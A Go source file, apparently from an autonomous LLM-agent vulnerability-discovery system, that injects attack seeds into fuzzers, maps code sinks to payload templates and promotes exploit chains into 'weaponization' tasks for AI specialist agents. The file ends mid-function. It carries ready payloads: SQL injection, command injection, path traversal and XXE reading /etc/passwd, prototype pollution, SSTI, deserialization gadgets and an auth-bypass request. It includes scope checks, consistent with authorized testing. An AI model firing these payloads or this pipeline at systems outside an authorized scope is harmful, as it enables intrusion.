package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"path/filepath"
	"strings"

	"github.com/Autumn-27/artex/db"
	actool "github.com/Autumn-27/norma/tool"
)

// TriggerTaskBreakthrough executes an OODA plateau-breaking pivot for taskID
// and dispatches an open specialist intent into ts when provided.
func TriggerTaskBreakthrough(ctx context.Context, ts *db.ExplorationStore, as *db.AssetStore, taskID int64, ownerNode int64, strategy, reason string, notify func()) (map[string]any, error) {
	tb := GetTaskBlackboard(taskID)
	if strategy == "" {
		strategy = tb.StagnationInfo().SuggestedPivot
	}

	res, err := NewOODALoopEngine().executeBreakthroughCore(ctx, taskID, strategy, false)
	if err != nil {
		return nil, err
	}

	intentCreated := false
	if ts != nil {
		tmp := NewToolSet(ts, "ooda-breakthrough")
		tmp.SetTaskID(taskID)
		if as != nil {
			tmp.SetAssetStore(as, as.Companies())
		}
		tmp.SetNotify(notify)

		specialist := SpecialistRole(fmt.Sprint(res["target"]))
		actionDesc := fmt.Sprint(res["action"])
		summary := fmt.Sprintf("[OODA Plateau Breakthrough: %s] %s", strategy, actionDesc)
		if reason != "" {
			summary += " Reason: " + reason
		}
		var breakthroughAssetID int64
		if ownerNode > 0 {
			if ownerN, nerr := ts.GetNodeWithSources(ownerNode); nerr == nil && ownerN != nil {
				for _, aid := range ownerN.Anchors {
					if aid > 0 {
						breakthroughAssetID = aid
						break
					}
				}
				if breakthroughAssetID == 0 && len(ownerN.Payload) > 0 {
					var op struct {
						AssetIDs []int64 `json:"asset_ids"`
					}
					if json.Unmarshal(ownerN.Payload, &op) == nil {
						for _, aid := range op.AssetIDs {
							if aid > 0 {
								breakthroughAssetID = aid
								break
							}
						}
					}
				}
			}
		}
		if breakthroughAssetID == 0 {
			if rt := PeekTaskCRSRuntime(taskID); rt != nil && rt.PG != nil {
				for _, p := range rt.PG.List() {
					if p.AssetID > 0 {
						breakthroughAssetID = p.AssetID
						break
					}
				}
			}
		}
		if intentID, created, derr := tmp.dispatchBlackboardIntent(summary, specialist, breakthroughAssetID, ownerNode, 9); derr == nil && intentID > 0 {
			res["dispatched_intent_id"] = intentID
			res["intent_created"] = created
			intentCreated = created
		}
	}

	injected := injectBreakthroughSeeds(taskID, strategy, nil)
	if len(injected) > 0 {
		res["injected_fuzz_seeds"] = injected
	}
	var rtPG *PrimitiveGraph
	if rt := PeekTaskCRSRuntime(taskID); rt != nil {
		rtPG = rt.PG
	}
	if ts != nil && rtPG != nil {
		if bridgeRes, berr := BridgeIncompleteChains(ctx, rtPG, ts, as, taskID, ownerNode, "", notify); berr == nil {
			if n, _ := bridgeRes["bridged_count"].(int); n > 0 {
				res["bridged_chains"] = bridgeRes
				intentCreated = true
			}
		}
	}
	if ts == nil || len(injected) > 0 {
		tb.ResetStagnation()
		res["stagnation_reset"] = true
	} else if intentCreated {
		// Record progress timestamp without prematurely erasing stagnation history until real yield lands.
		res["stagnation_reset"] = false
		res["breakthrough_dispatched"] = true
	} else {
		res["stagnation_reset"] = false
	}

	res["task_id"] = taskID
	res["operator_reason"] = reason
	return res, nil
}

// injectBreakthroughSeeds pushes concrete tactical seeds into active binary/API fuzzer daemons
// so plateau breakthroughs execute immediately in live campaigns without waiting another LLM turn.
func injectBreakthroughSeeds(taskID int64, strategy string, customHints []string) []map[string]any {
	rt := PeekTaskCRSRuntime(taskID)
	if rt == nil {
		return nil
	}
	var injected []map[string]any

	if rt.FuzzMgr != nil {
		sessions := rt.FuzzMgr.ListSessions()
		if len(sessions) > 0 {
			seeds := make([][]byte, 0, 4+len(customHints))
			for _, h := range customHints {
				if ht := strings.TrimSpace(h); ht != "" {
					seeds = append(seeds, []byte(ht))
				}
			}
			switch strategy {
			case "pivot_to_grammar_fuzzing":
				seeds = append(seeds,
					[]byte(`{"role":"admin","__proto__":{"isAdmin":true},"items":[[[[[]]]]]}`),
					[]byte(`SELECT ' OR 1=1;-- %n%s%p%x`),
				)
			case "pivot_to_concolic_angr", "pivot_to_static_cpg":
				seeds = append(seeds,
					[]byte("\x00\xff\xff\xff\xff\x7f\xff\xff\xff../../../../etc/passwd\x00"),
					[]byte("A"+strings.Repeat("B", 256)+"%n%n"),
				)
			case "pivot_to_parser_differential":
				seeds = append(seeds,
					[]byte("GET /api/..;/admin HTTP/1.1\r\nX-Original-URL: /admin\r\n\r\n"),
					[]byte(`{"role":"user","role":"admin","__proto__":{"polluted":true}}`),
				)
			default:
				seeds = append(seeds, []byte(`{"id":"1","cmd":";id;","size":4294967295}`))
			}
			for _, s := range sessions {
				if !s.IsRunning {
					continue
				}
				count := 0
				for i, sd := range seeds {
					if _, err := rt.FuzzMgr.InjectSeed(s.SessionID, sd, fmt.Sprintf("breakthrough_%s_%d", strategy, i)); err == nil {
						count++
					}
				}
				if count > 0 {
					injected = append(injected, map[string]any{
						"engine":     "fuzz_manager",
						"session_id": s.SessionID,
						"count":      count,
					})
				}
			}
		}
	}

	if rt.APIFuzzMgr != nil {
		apiSessions := rt.APIFuzzMgr.ListSessions()
		if len(apiSessions) > 0 {
			apiSeeds := []map[string]any{
				{
					"method": "POST",
					"path":   "/admin",
					"body":   map[string]any{"role": "admin", "is_admin": true, "url": "__OAST_URL__"},
				},
				{
					"method": "GET",
					"path":   "/graphql",
					"query":  map[string]any{"query": "{__schema{types{name}}}"},
				},
			}
			for _, h := range customHints {
				if p := strings.TrimSpace(h); strings.HasPrefix(p, "/") {
					apiSeeds = append(apiSeeds, map[string]any{"method": "GET", "path": p, "query": map[string]any{"q": "' OR '1'='1"}})
				}
			}
			for _, s := range apiSessions {
				if !s.IsRunning {
					continue
				}
				count := 0
				for _, sd := range apiSeeds {
					if err := rt.APIFuzzMgr.InjectSeed(s.SessionID, sd); err == nil {
						count++
					}
				}
				if count > 0 {
					injected = append(injected, map[string]any{
						"engine":     "api_fuzz_manager",
						"session_id": s.SessionID,
						"count":      count,
					})
				}
			}
		}
	}
	return injected
}

func isNativeBinaryLang(lang string) bool {
	switch strings.ToLower(strings.TrimSpace(lang)) {
	case "c", "cpp", "c++", "cc", "cxx", "h", "hpp", "hh", "hxx", "rust", "rs", "go", "golang", "zig", "asm", "s", "native", "c/c++":
		return true
	default:
		return false
	}
}

func inferNativeLangFromFiles(files ...string) string {
	for _, f := range files {
		ext := strings.ToLower(filepath.Ext(strings.TrimSpace(f)))
		switch ext {
		case ".c", ".h":
			return "c"
		case ".cc", ".cpp", ".cxx", ".hpp", ".hh", ".hxx":
			return "cpp"
		case ".rs":
			return "rust"
		case ".go":
			return "go"
		}
	}
	return ""
}

func detectBinaryTargetKind(binPath string) string {
	low := strings.ToLower(strings.TrimSpace(binPath))
	switch {
	case strings.HasSuffix(low, ".exe"), strings.HasSuffix(low, ".dll"):
		return "pe"
	case strings.HasSuffix(low, ".so"):
		return "jni_so"
	default:
		return "elf"
	}
}

// classifyStaticSink returns the seed plane ("binary" or "http") and canonical sink class + HTTP template payload.
// When an optional native language (c/cpp/rust/go) is passed, sinks stay on the "binary" plane.
func classifyStaticSink(raw string, lang ...string) (plane string, sinkClass string, httpTemplate string) {
	low := strings.ToLower(strings.TrimSpace(raw))
	switch {
	case strings.Contains(low, "system(") || strings.Contains(low, "popen") || strings.Contains(low, "exec.command") || strings.Contains(low, "runtime.getruntime") || strings.Contains(low, "processbuilder") || strings.Contains(low, "child_process") || strings.Contains(low, "subprocess") || strings.Contains(low, "shell_exec") || strings.Contains(low, "passthru") || strings.Contains(low, "command::new") || strings.Contains(low, "os.system") || strings.Contains(low, "exec(") || strings.Contains(low, "cmdi"):
		plane, sinkClass, httpTemplate = "http", "CMDI", ";echo __ARTEX_CMD__;id"
	case strings.Contains(low, "ssti") || strings.Contains(low, "render_template") || strings.Contains(low, "jinja") || strings.Contains(low, "twig") || strings.Contains(low, "freemarker") || strings.Contains(low, "eval(") || strings.Contains(low, "template"):
		plane, sinkClass, httpTemplate = "http", "SSTI", "{{1337*7331}}"
	case strings.Contains(low, "sql") || strings.Contains(low, ".query(") || strings.Contains(low, "db.query") || strings.Contains(low, "queryraw") || strings.Contains(low, "select ") || strings.Contains(low, "gorm") || strings.Contains(low, "jdbc") || strings.Contains(low, "pdo->"):
		plane, sinkClass, httpTemplate = "http", "SQLI", "' OR 1=1--"
	case strings.Contains(low, "ssrf") || strings.Contains(low, "http.get") || strings.Contains(low, "urllib") || strings.Contains(low, "curl") || strings.Contains(low, "fetch(") || strings.Contains(low, "axios"):
		plane, sinkClass, httpTemplate = "http", "SSRF", "__OAST_URL__"
	case strings.Contains(low, "innerhtml") || strings.Contains(low, "dangerouslysetinnerhtml") || strings.Contains(low, "document.write") || strings.Contains(low, "outerhtml") || strings.Contains(low, "xss"):
		plane, sinkClass, httpTemplate = "http", "XSS", "<svg/onload=alert(1)>"
	case strings.Contains(low, "__proto__") || strings.Contains(low, "prototype") || strings.Contains(low, "deepmerge") || strings.Contains(low, "lodash.merge"):
		plane, sinkClass, httpTemplate = "http", "PROTOTYPE_POLLUTION", `{"__proto__":{"polluted":"artex"}}`
	case strings.Contains(low, "send_file") || strings.Contains(low, "sendfile") || strings.Contains(low, "fs.readfile") || strings.Contains(low, "os.readfile") || strings.Contains(low, "os.open") || strings.Contains(low, "filepath") || strings.Contains(low, "file_get_contents"):
		plane, sinkClass, httpTemplate = "http", "TRAVERSAL", "../../../../../../etc/passwd"
	case strings.Contains(low, "xml") || strings.Contains(low, "xxe") || strings.Contains(low, "saxparser") || strings.Contains(low, "domparser") || strings.Contains(low, "documentbuilder") || strings.Contains(low, "etree"):
		plane, sinkClass, httpTemplate = "http", "DESER_XXE", "<!DOCTYPE x [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><x>&xxe;</x>"
	case strings.Contains(low, "yaml"):
		plane, sinkClass, httpTemplate = "http", "DESER", "!!python/object/apply:str ['artex_yaml_deser']"
	case strings.Contains(low, "pickle") || strings.Contains(low, "unserialize") || strings.Contains(low, "objectinputstream") || strings.Contains(low, "readobject") || strings.Contains(low, "fastjson") || strings.Contains(low, "jackson") || strings.Contains(low, "unmarshal") || strings.Contains(low, "deser"):
		plane, sinkClass, httpTemplate = "http", "DESER", `{"@type":"java.net.Inet4Address","val":"__OAST_URL__"}`
	case strings.Contains(low, "memcpy") || strings.Contains(low, "strcpy") || strings.Contains(low, "strncpy") || strings.Contains(low, "sprintf") || strings.Contains(low, "snprintf") || strings.Contains(low, "strcat") || strings.Contains(low, "strncat") || strings.Contains(low, "gets") || strings.Contains(low, "scanf") || strings.Contains(low, "malloc") || strings.Contains(low, "realloc") || strings.Contains(low, "free"):
		plane, sinkClass, httpTemplate = "binary", "MEMORY", ""
	case strings.Contains(low, "printf(") || strings.Contains(low, "fprintf("):
		plane, sinkClass, httpTemplate = "binary", "FORMAT_STRING", ""
	default:
		plane, sinkClass, httpTemplate = "binary", "GENERIC_SINK", ""
	}
	if len(lang) > 0 && isNativeBinaryLang(lang[0]) {
		plane = "binary"
		httpTemplate = ""
	}
	return plane, sinkClass, httpTemplate
}

// forwardStaticSinksToFuzzers converts source-audit / CPG taint findings into strictly
// plane-separated seeds: raw byte seeds -> FuzzMgr (binary plane), HTTP templates -> APIFuzzMgr (http plane),
// and queues seeds onto CRSRuntime when daemons have not started yet so startup drains them automatically.
func forwardStaticSinksToFuzzers(t *ToolSet, sourceTool string, patterns, sinks, endpoints []string) []map[string]any {
	return forwardStaticSinksToFuzzersWithLang(t, sourceTool, "", patterns, sinks, endpoints)
}

// forwardStaticSinksToFuzzersWithLang extends forwardStaticSinksToFuzzers with source language awareness
// and optional native binary targets so C/C++/Rust/Go sinks emit CRSBinaryTarget / harness-synthesis
// directives rather than raw C snippet HTTP or RawBytes seeds.
func forwardStaticSinksToFuzzersWithLang(t *ToolSet, sourceTool, lang string, patterns, sinks, endpoints []string, binaryTargets ...string) []map[string]any {
	if t == nil {
		return nil
	}
	rt := t.CRSRuntime()
	if rt == nil && t.taskID > 0 {
		rt = GetTaskCRSRuntime(t.taskID, t.ps)
	}
	if rt == nil {
		return nil
	}

	var forwarded []map[string]any
	seenBin := map[string]bool{}
	seenHTTP := map[string]bool{}
	seenDirectives := map[string]bool{}
	var binSeeds []CRSSeedPayload
	var httpSeeds []CRSSeedPayload
	nativeLang := isNativeBinaryLang(lang)

	if nativeLang {
		for _, bt := range binaryTargets {
			bt = strings.TrimSpace(bt)
			if bt == "" {
				continue
			}
			if rt.QueueBinaryTarget(CRSBinaryTarget{
				Path:   bt,
				Kind:   detectBinaryTargetKind(bt),
				Source: sourceTool,
			}) {
				forwarded = append(forwarded, map[string]any{
					"engine":        "crs_binary_targets",
					"binary":        bt,
					"language":      strings.ToLower(strings.TrimSpace(lang)),
					"queued_target": true,
				})
			}
		}
	}

	enqueueRaw := func(raw string) {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			return
		}
		raw = truncateUTF8Bytes(raw, 256)
		plane, sClass, httpTmpl := classifyStaticSink(raw, lang)
		if plane == "http" && httpTmpl != "" {
			key := sClass + "|" + httpTmpl + "|" + raw
			if !seenHTTP[key] {
				seenHTTP[key] = true
				httpSeeds = append(httpSeeds, CRSSeedPayload{
					Kind:      "http",
					SinkClass: sClass,
					Method:    "POST",
					Param:     "input",
					Pattern:   httpTmpl,
					Source:    sourceTool,
				})
			}
			// Never mix HTTP JSON/SQL strings into binary fuzzing byte buffers unless pattern is also raw/memory.
			return
		}
		if nativeLang {
			// C/C++/Rust/Go sinks stay on the binary plane as harness-synthesis / target directives
			// rather than queueing raw C source text as fuzzing input bytes.
			dKey := sClass + "|" + raw
			if !seenDirectives[dKey] {
				seenDirectives[dKey] = true
				forwarded = append(forwarded, map[string]any{
					"engine":           "harness_synthesis_directive",
					"plane":            "binary",
					"language":         strings.ToLower(strings.TrimSpace(lang)),
					"sink_class":       sClass,
					"sink":             raw,
					"recommended_tool": "build_synthesize_viable_harness",
				})
			}
			return
		}
		if !seenBin[raw] {
			seenBin[raw] = true
			binSeeds = append(binSeeds, CRSSeedPayload{
				Kind:      "binary",
				SinkClass: sClass,
				RawBytes:  []byte(raw),
				Source:    sourceTool,
			})
		}
	}

	for _, p := range patterns {
		enqueueRaw(p)
	}
	for _, s := range sinks {
		enqueueRaw(s)
	}

	// Queue into persistent typed CRSRuntime buffers first if running daemons are absent (or always record queued items).
	queuedBin, queuedHTTP := 0, 0
	runningFuzz := 0
	if rt.FuzzMgr != nil {
		for _, sess := range rt.FuzzMgr.ListSessions() {
			if sess.IsRunning {
				runningFuzz++
			}
		}
	}
	if runningFuzz == 0 {
		for _, bs := range binSeeds {
			if rt.QueueBinarySeed(bs) {
				queuedBin++
			}
		}
	} else {
		for _, sess := range rt.FuzzMgr.ListSessions() {
			if !sess.IsRunning {
				continue
			}
			count := 0
			for i, bs := range binSeeds {
				if i >= 8 {
					if rt.QueueBinarySeed(bs) {
						queuedBin++
					}
					continue
				}
				if _, err := rt.FuzzMgr.InjectSeed(sess.SessionID, bs.RawBytes, sourceTool); err == nil {
					count++
				}
			}
			if count > 0 {
				forwarded = append(forwarded, map[string]any{"engine": "fuzz_manager", "session_id": sess.SessionID, "seeds": count})
			}
		}
	}

	runningAPI := 0
	if rt.APIFuzzMgr != nil {
		for _, sess := range rt.APIFuzzMgr.ListSessions() {
			if sess.IsRunning {
				runningAPI++
			}
		}
	}
	epList := make([]string, 0, len(endpoints))
	epSeen := map[string]bool{}
	for _, ep := range endpoints {
		ep = strings.TrimSpace(ep)
		if ep == "" {
			continue
		}
		if strings.HasPrefix(ep, "http://") || strings.HasPrefix(ep, "https://") {
			if allowed, _ := t.checkTaskScope(ep); !allowed {
				continue
			}
		}
		if !epSeen[ep] {
			epSeen[ep] = true
			epList = append(epList, ep)
		}
	}
	if runningAPI == 0 {
		for _, hs := range httpSeeds {
			if len(epList) > 0 {
				for _, ep := range epList {
					hsCopy := hs
					hsCopy.Path = ep
					if rt.QueueHTTPSeed(hsCopy) {
						queuedHTTP++
					}
				}
			} else if rt.QueueHTTPSeed(hs) {
				queuedHTTP++
			}
		}
	} else {
		buildAPISeed := func(pathPart string, hs CRSSeedPayload) map[string]any {
			tmpl := hs.Pattern
			if tmpl == "" {
				tmpl = "' OR 1=1--"
			}
			sinkClass := hs.SinkClass
			if sinkClass == "" {
				sinkClass = "SQLI"
			}
			method := httpMethodForSinkClass(sinkClass)
			seed := map[string]any{
				"method": method,
				"path":   pathPart,
			}
			switch sinkClass {
			case "SSRF":
				seed["query"] = map[string]any{"url": "__OAST_URL__", "callback": "__OAST_URL__"}
			case "TRAVERSAL":
				seed["query"] = map[string]any{"file": tmpl, "path": tmpl}
			case "DESER_XXE":
				seed["headers"] = map[string]string{"Content-Type": "application/xml"}
				seed["body"] = tmpl
			case "DESER":
				if strings.HasPrefix(strings.TrimSpace(tmpl), "!!") {
					seed["headers"] = map[string]string{"Content-Type": "application/x-yaml"}
					seed["body"] = tmpl
				} else {
					seed["headers"] = map[string]string{"Content-Type": "application/json"}
					seed["body"] = tmpl
				}
			case "PROTOTYPE_POLLUTION":
				seed["headers"] = map[string]string{"Content-Type": "application/json"}
				seed["body"] = tmpl
			default:
				if method == "POST" {
					seed["body"] = map[string]any{"input": tmpl, "cmd": tmpl, "query": tmpl}
				} else {
					seed["query"] = map[string]any{"input": tmpl, "q": tmpl}
				}
			}
			return seed
		}

		seedTargets := epList
		if len(seedTargets) == 0 {
			seedTargets = []string{"/"}
		}
		seedsToSend := httpSeeds
		if len(seedsToSend) == 0 {
			seedsToSend = []CRSSeedPayload{{Kind: "http", SinkClass: "SQLI", Method: "POST", Pattern: "' OR 1=1--"}}
		}
		for _, sess := range rt.APIFuzzMgr.ListSessions() {
			if !sess.IsRunning {
				continue
			}
			count := 0
			sent := 0
			for _, ep := range seedTargets {
				pathPart := ep
				if !strings.HasPrefix(pathPart, "http") && !strings.HasPrefix(pathPart, "/") {
					pathPart = "/" + pathPart
				}
				for _, hs := range seedsToSend {
					if sent >= 24 {
						hsCopy := hs
						hsCopy.Path = pathPart
						if rt.QueueHTTPSeed(hsCopy) {
							queuedHTTP++
						}
						continue
					}
					sent++
					if err := rt.APIFuzzMgr.InjectSeed(sess.SessionID, buildAPISeed(pathPart, hs)); err == nil {
						count++
					}
				}
			}
			if count > 0 {
				forwarded = append(forwarded, map[string]any{"engine": "api_fuzz_manager", "session_id": sess.SessionID, "seeds": count})
			}
		}
	}
	if queuedBin > 0 || queuedHTTP > 0 {
		forwarded = append(forwarded, map[string]any{
			"engine":              "crs_seed_queues",
			"queued_binary_seeds": queuedBin,
			"queued_http_seeds":   queuedHTTP,
		})
	}
	return forwarded
}

func httpMethodForSinkClass(sinkClass string) string {
	switch sinkClass {
	case "DESER_XXE", "DESER", "XXE", "CMDI", "SSTI", "SQLI", "PROTOTYPE_POLLUTION", "UPLOAD":
		return "POST"
	default:
		return "GET"
	}
}

// PromoteTaskExploitChain promotes a satisfied chain (by goal primitive ID)
// and enqueues a RoleExploitArchitect weaponization intent into ts when attached.
func PromoteTaskExploitChain(ctx context.Context, pg *PrimitiveGraph, ts *db.ExplorationStore, as *db.AssetStore, taskID int64, goalID string, notify func()) (map[string]any, error) {
	if pg == nil {
		return nil, fmt.Errorf("primitive graph not initialized")
	}

	tb := GetTaskBlackboard(taskID)
	snap := tb.ComputeSnapshot(pg)

	var matchedChain *ExploitChain
	for _, c := range snap.ReadyChains {
		if c.GoalPrimitive.ID == goalID {
			matchedChain = &c
			break
		}
	}

	if matchedChain == nil {
		for _, inc := range snap.IncompleteChains {
			if inc.GoalPrimitive.ID == goalID {
				return map[string]any{
					"status":               "chain_incomplete",
					"goal":                 inc.GoalPrimitive,
					"satisfied_steps":      inc.SatisfiedSteps,
					"missing_requirements": inc.UnsatisfiedRequirements,
					"recommendation":       "Hunt missing capabilities before weaponization.",
				}, nil
			}
		}
		return nil, fmt.Errorf("no chain found for goal primitive '%s'", goalID)
	}

	type chainStepSpec struct {
		Step        int      `json:"step"`
		ID          string   `json:"primitive_id"`
		Class       string   `json:"class"`
		Name        string   `json:"name"`
		URL         string   `json:"url,omitempty"`
		Host        string   `json:"host,omitempty"`
		Endpoint    string   `json:"endpoint,omitempty"`
		Method      string   `json:"method,omitempty"`
		Param       string   `json:"param,omitempty"`
		PayloadHint string   `json:"payload_hint,omitempty"`
		AuthTrick   string   `json:"auth_trick,omitempty"`
		AssetID     int64    `json:"asset_id,omitempty"`
		SourceNode  int64    `json:"source_node,omitempty"`
		Yields      []string `json:"yields,omitempty"`
		Requires    []string `json:"requires,omitempty"`
	}
	stepSpecs := make([]chainStepSpec, 0, len(matchedChain.Steps))
	seenHosts := map[string]bool{}
	for idx, st := range matchedChain.Steps {
		sp := chainStepSpec{
			Step:       idx + 1,
			ID:         st.ID,
			Class:      string(st.Class),
			Name:       st.Name,
			AssetID:    st.AssetID,
			SourceNode: st.SourceNode,
		}
		if u, ok := st.Context["url"].(string); ok {
			sp.URL = u
		}
		if h, ok := st.Context["host"].(string); ok {
			sp.Host = h
			if h != "" {
				seenHosts[strings.ToLower(strings.TrimSpace(h))] = true
			}
		}
		if ep, ok := st.Context["endpoint"].(string); ok {
			sp.Endpoint = ep
		}
		if m, ok := st.Context["method"].(string); ok {
			sp.Method = m
		}
		if pm, ok := st.Context["param"].(string); ok {
			sp.Param = pm
		}
		if pl, ok := st.Context["payload"].(string); ok {
			sp.PayloadHint = truncateUTF8Bytes(pl, 220)
		}
		if at, ok := st.Context["header"].(string); ok {
			sp.AuthTrick = at
		} else if at, ok := st.Context["waf_bypass"].(string); ok {
			sp.AuthTrick = at
		}
		for _, y := range st.Yields {
			sp.Yields = append(sp.Yields, y.Type+":"+y.Key)
		}
		for _, r := range st.Requires {
			sp.Requires = append(sp.Requires, r.Type+":"+r.Key)
		}
		stepSpecs = append(stepSpecs, sp)
	}
	var matchedBypasses []WinningBypass
	for _, wb := range snap.WinningBypasses {
		if len(seenHosts) == 0 || seenHosts[strings.ToLower(strings.TrimSpace(wb.Host))] {
			matchedBypasses = append(matchedBypasses, wb)
			if len(matchedBypasses) >= 4 {
				break
			}
		}
	}

	targetRole := ReadyChainSpecialist(*matchedChain)

	out := map[string]any{
		"status":              "promoted",
		"target_specialist":   targetRole,
		"goal_primitive":      matchedChain.GoalPrimitive,
		"steps_count":         matchedChain.TotalSteps,
		"chain_steps":         stepSpecs,
		"suggested_toolchain": []string{"forge_verify_chain_pov", "forge_synthesize_pov", "sandbox_verify_pov", "remediation_synthesize_patch"},
		"directive": fmt.Sprintf(
			"Synthesize weaponized PoV for %s against %s. Reuse winning_bypasses & pipe step tokens cleanly via forge_verify_chain_pov.",
			matchedChain.GoalPrimitive.Class, matchedChain.GoalPrimitive.Name,
		),
	}
	if len(matchedBypasses) > 0 {
		out["winning_bypasses"] = matchedBypasses
	}

	if ts != nil {
		// Prevent infinite chain re-dispatch while allowing transient blocked/exhausted retries up to ChainBridgeAttempts.
		if nodes, nerr := ts.ListByKind(db.KindIntent, 2000); nerr == nil {
			marker := "primitive " + matchedChain.GoalPrimitive.ID
			finishedAttempts := 0
			var lastFinished *db.Node
			for _, n := range nodes {
				if !strings.Contains(string(n.Payload), marker) {
					continue
				}
				if n.State == "open" || n.State == "running" {
					tb.MarkChainPromoted(matchedChain.GoalPrimitive.ID, n.ID)
					out["dispatched_intent_id"] = n.ID
					out["intent_created"] = false
					out["note"] = "weaponization intent already active"
					return out, nil
				}
				if n.State == "done" {
					tb.MarkChainSettled(matchedChain.GoalPrimitive.ID)
					pg.UpdateState(matchedChain.GoalPrimitive.ID, "consumed")
					return map[string]any{
						"status":               "already_settled",
						"goal_primitive":       matchedChain.GoalPrimitive,
						"settled_by_intent":    n.ID,
						"settled_intent_state": n.State,
					}, nil
				}
				if n.State == "exhausted" || n.State == "blocked" || n.State == "stopped" {
					finishedAttempts++
					lastFinished = n
				}
			}
			capProf := EffectiveCapabilityProfile(taskID)
			maxChainAttempts := capProf.ChainBridgeAttempts
			chainUnlimited := capProf.IsKnobUnlimited(maxChainAttempts)
			if !chainUnlimited && maxChainAttempts <= 0 {
				maxChainAttempts = 1
			}
			stalledUnlimited := false
			if chainUnlimited && capProf.Protection.UnlimitedStallCutoff > 0 {
				stalledUnlimited = tb.StagnationInfo().ConsecutiveStagnantRounds >= capProf.Protection.UnlimitedStallCutoff
			}
			if ((!chainUnlimited && finishedAttempts >= maxChainAttempts) || stalledUnlimited) && lastFinished != nil {
				tb.MarkChainSettled(matchedChain.GoalPrimitive.ID)
				pg.UpdateState(matchedChain.GoalPrimitive.ID, "consumed")
				return map[string]any{
					"status":               "already_settled",
					"goal_primitive":       matchedChain.GoalPrimitive,
					"settled_by_intent":    lastFinished.ID,
					"settled_intent_state": lastFinished.State,
					"attempts_exhausted":   finishedAttempts,
				}, nil
			}
		}

		tmp := NewToolSet(ts, "ooda-promote")
		tmp.SetTaskID(taskID)
		if as != nil {
			tmp.SetAssetStore(as, as.Companies())
		}
		tmp.SetNotify(notify)
		stepsJSON, _ := json.Marshal(stepSpecs)
		bypassSuffix := ""
		if len(matchedBypasses) > 0 {
			if bj, err := json.Marshal(matchedBypasses); err == nil {
				bypassSuffix = " winning_bypasses=" + string(bj)
			}
		}
		summary := fmt.Sprintf(
			"Verify & escalate satisfied %d-step exploit chain toward [%s] %s (primitive %s) using forge_verify_chain_pov (non-destructive causal steps + cookie:/json:/regex: extractors) before report_finding. chain_steps=%s%s",
			matchedChain.TotalSteps, matchedChain.GoalPrimitive.Class, matchedChain.GoalPrimitive.Name, matchedChain.GoalPrimitive.ID, string(stepsJSON), bypassSuffix,
		)
		if intentID, created, derr := tmp.dispatchBlackboardIntent(summary, targetRole, matchedChain.GoalPrimitive.AssetID, matchedChain.GoalPrimitive.SourceNode, 10); derr == nil && intentID > 0 {
			tb.MarkChainPromoted(matchedChain.GoalPrimitive.ID, intentID)
			out["dispatched_intent_id"] = intentID
			out["intent_created"] = created
		}
	}
	return out, nil
}

// blackboardGetState returns the unified autonomous blackboard intelligence block.
func (t *ToolSet) blackboardGetState() actool.CoreTool {
	return readTool(
		"blackboard_get_state",
		"Retrieve the central cyber reasoning blackboard state for the active task. Inspects active exploit primitives, ready multi-stage exploit chains, unsatisfied capability requirements, exploration velocity, stagnation scores, and prioritized specialist recommendations.",
		map[string]any{
			"type":       "object",
			"properties": map[string]any{},
		},
		func(ctx context.Context, input json.RawMessage) (actool.Result, error) {
			tb := GetTaskBlackboard(t.taskID)
			pg := t.PrimitiveGraph()
			snap := tb.ComputeSnapshot(pg)
			return jsonResult(snap)
		},
	)
}

// blackboardBreakPlateau triggers an autonomous tactical pivot to break coverage stagnation.
func (t *ToolSet) blackboardBreakPlateau() actool.CoreTool {
	return writeTool(
		"blackboard_break_plateau",
		"Execute an autonomous plateau-breaking tactical mutation when exploration velocity stagnates. Dynamically rotates attack vectors across the kill chain: pivoting to static CPG taint matrices, angr concolic symbolic execution, grammar corpus mutation, or single-packet concurrency strikes.",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"strategy": map[string]any{
					"type":        "string",
					"enum":        BreakthroughStrategyKeys(),
					"description": "Specific breakthrough strategy to execute (leave empty to use blackboard's auto-recommended pivot).",
				},
				"reason": map[string]any{
					"type":        "string",
					"description": "Optional tactical rationale for the breakthrough pivot.",
				},
			},
		},
		func(ctx context.Context, input json.RawMessage) (actool.Result, error) {
			var in struct {
				Strategy string `json:"strategy"`
				Reason   string `json:"reason"`
			}
			_ = json.Unmarshal(input, &in)

			res, err := TriggerTaskBreakthrough(ctx, t.ts, t.as, t.taskID, t.ownerNode, in.Strategy, in.Reason, t.notify)
			if err != nil {
				return jsonResult(map[string]any{"error": fmt.Sprintf("breakthrough failed: %v", err)})
			}
			return jsonResult(res)
		},
	)
}

// blackboardPromoteChain promotes a satisfied exploit chain to an active weaponization directive.
func (t *ToolSet) blackboardPromoteChain() actool.CoreTool {
	return writeTool(
		"blackboard_promote_chain",
		"Promote a solved multi-stage exploit chain from the blackboard into an active weaponization task. Formulates complete step-by-step PoV synthesis instructions, binds input capabilities, and routes execution to RoleExploitArchitect.",
		map[string]any{
			"type": "object",
			"properties": map[string]any{
				"goal_id": map[string]any{
					"type":        "string",
					"description": "Primitive ID of the target goal to weaponize (e.g. Code Execution, Auth Bypass, Arbitrary Write).",
				},
			},
			"required": []any{"goal_id"},
		},
		func(ctx context.Context, input json.RawMessage) (actool.Result, error) {
			var in struct {
				GoalID string `json:"goal_id"`
			}
			if err := json.Unmarshal(input, &in); err != nil {
				return jsonResult(map[string]any{"error": fmt.Sprintf("invalid input: %v", err)})
			}

			pg := t.PrimitiveGraph()
			out, err := PromoteTaskExploitChain(ctx, pg, t.ts, t.as, t.taskID, in.GoalID, t.notify)
			if err != nil {
				return jsonResult(map[string]any{"error": err.Error()})
			}
			return jsonResult(out)
		},
	)
}

func selectChainBridgePlan(inc IncompleteExploitChain) (SpecialistRole, string, string) {
	role := RoleExploitArchitect
	dim := dimRCE
	actions := make([]string, 0, len(inc.UnsatisfiedRequirements))
	for _, req := range inc.UnsatisfiedRequirements {
		k := strings.ToUpper(strings.TrimSpace(req.Type + ":" + req.Key))
		switch {
		case strings.Contains(k, "BASE_ADDRESS") || strings.Contains(k, "KASLR") || strings.Contains(k, "CANARY") || strings.Contains(k, "MEMORY"):
			role = RoleDebuggerTriage
			dim = dimMemory
			actions = append(actions, fmt.Sprintf("%s (locate info leak or inspect runtime layout via debugger_triage_binary / forge_concolic_solve_path / cpg_scan_taint_paths)", k))
		case strings.Contains(k, "INTERNAL_ACCESS") || strings.Contains(k, "SSRF") || strings.Contains(k, "METADATA") || strings.Contains(k, "SERVICE_ACCESS") || strings.Contains(k, "LATERAL"):
			dim = dimSSRF
